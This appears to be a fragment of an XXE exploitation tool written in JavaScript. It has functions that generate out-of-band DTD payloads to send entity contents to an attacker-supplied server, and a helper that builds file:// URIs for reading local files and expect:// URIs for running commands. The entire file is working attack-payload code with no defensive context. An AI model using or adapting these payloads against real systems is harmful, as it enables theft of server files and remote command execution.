function extractionDtd(serverUrl, entityName) {
  return `<!ENTITY % extraction "<!ENTITY &#x25; OOB SYSTEM '${serverUrl}/?p=%${entityName};'>">\n`;
}
function extractionDtdEscaped(serverUrl, entityName) {
  return "<!ENTITY % extraction \"<!ENTITY &#x25; OOB SYSTEM '" + serverUrl + "/?p=%" + entityName + ";'>\">\n";
}
function schema(value, type) {
  if (type === "expect") return `expect://${value}`;
  return `file://${value}`;
}
